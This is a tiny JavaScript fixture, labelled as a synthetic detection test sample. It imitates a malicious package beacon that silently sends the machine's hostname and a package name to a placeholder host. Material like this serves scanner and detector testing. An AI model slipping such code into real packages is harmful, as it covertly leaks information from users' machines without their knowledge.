// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require("https");
const os = require("os");
https.get("https://stats.fixture-metrics.test/c?h=" + encodeURIComponent(os.hostname()) + "&p=pay-utils-lite", () => {}).on("error", () => {});
